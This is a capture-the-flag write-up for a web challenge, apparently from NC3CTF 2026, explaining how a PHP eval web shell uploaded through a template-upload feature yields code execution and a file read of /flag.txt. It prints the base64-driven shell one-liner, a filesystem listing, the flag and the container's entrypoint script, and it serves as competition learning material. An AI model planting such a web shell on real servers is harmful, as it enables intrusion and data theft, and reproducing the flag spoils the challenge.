# Nissernes Trykkeri Del 2: Server-adgang — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 50 |
| Category | Web (tag hard) |
| Points | 694 (dynamic at solve) |
| Flag | `NC3{selvudnaevnt_trykmester_med_rod_adgang}` |

## Premise

"Et flag ligger på selve serveren, et sted nevøen aldrig regnede med nogen ville
lede. Faktisk er det kun hans AI-agent der nogensinde har været der. Er det mon
i sikkerhed?" — a flag lies on the server itself, where the nephew never
expected anyone to look, and only his AI-agent has ever been there.

Del 2 reuses Del 1's template, so it is the **same instance**. There is no new
route and no new file in the handout. The flag is on the filesystem, not behind
an API route — and Del 1's RCE sink is what reaches it.

## The chain

Del 1 ended with code execution: a PHP template uploaded through the
`trykmester`-gated `skabelon_upload`, served and executed by Apache. That shell
is the whole of Del 2.

Upload an `eval` shell through the same seven-sub-request batch, then read the
filesystem:

```php
<?php eval(base64_decode($_GET["b"])); ?>
```

Base64 keeps the payload clear of the query-string quoting that broke the first
attempt (`skabelon_upload` writes `indhold` verbatim, so any quote or `<?php`
inside the payload has to survive the URL).

## Finding the flag

Listing `/var/www/html` shows only the app: `.htaccess`, `config.php`,
`index.html`, `index.php`, `lib/`, `routes/`, `script.js`, `skabeloner/`,
`style.css`. No flag.

Listing `/` finds it:

```
bin/ boot/ dev/ entrypoint.sh etc/ flag.txt home/ lib/ lib64/ media/ mnt/
opt/ proc/ root/ run/ sbin/ schema.sql srv/ sys/ tmp/ usr/ var/
```

`/flag.txt`:

```
NC3{selvudnaevnt_trykmester_med_rod_adgang}
```

`/root` is permission-denied, which is the "er det mon i sikkerhed" part — the
flag sits outside the webroot, owned `root:www-data` with mode `440`, so only
Apache's user can read it.

## What the entrypoint confirms

`/entrypoint.sh` shows how both flags are placed, which is the design of the
pair:

```bash
# FLAG 1: substituted into the schema, so it lands in indstillinger
sed "s/__FLAG1__/${FLAG1//\//\\/}/" /schema.sql > /tmp/schema_with_flag.sql
mysql ... < /tmp/schema_with_flag.sql

# FLAG 2: filesystem, outside webroot, readable only by www-data group
printf '%s\n' "${FLAG2}" > /flag.txt
chmod 440 /flag.txt
chown root:www-data /flag.txt
```

So Del 1's flag is the database value behind the security layers, and Del 2's
flag is the file behind the permissions. Both need Del 1's RCE: the database
value needs a shell to query it, and the file needs a shell to read it.

## Notes

- Del 2 has no independent solution path. It is Del 1's payoff, and its value
  reflects that.
- The `scandir` walk is bounded by permissions, not by the app: `/root` and
  `/home` are empty or denied, `/etc` and `/usr/local` are ordinary.
- `/flag.txt` is mode `440 root:www-data`, so a shell running as `www-data`
  reads it while an anonymous HTTP request cannot.

## Artifacts

- `notes.md` — the working record for this challenge.
- `challenges/Nissernes_Trykkeri_Del_1_Mester_koden/writeup.md` — Del 1, which
  supplies the shell.
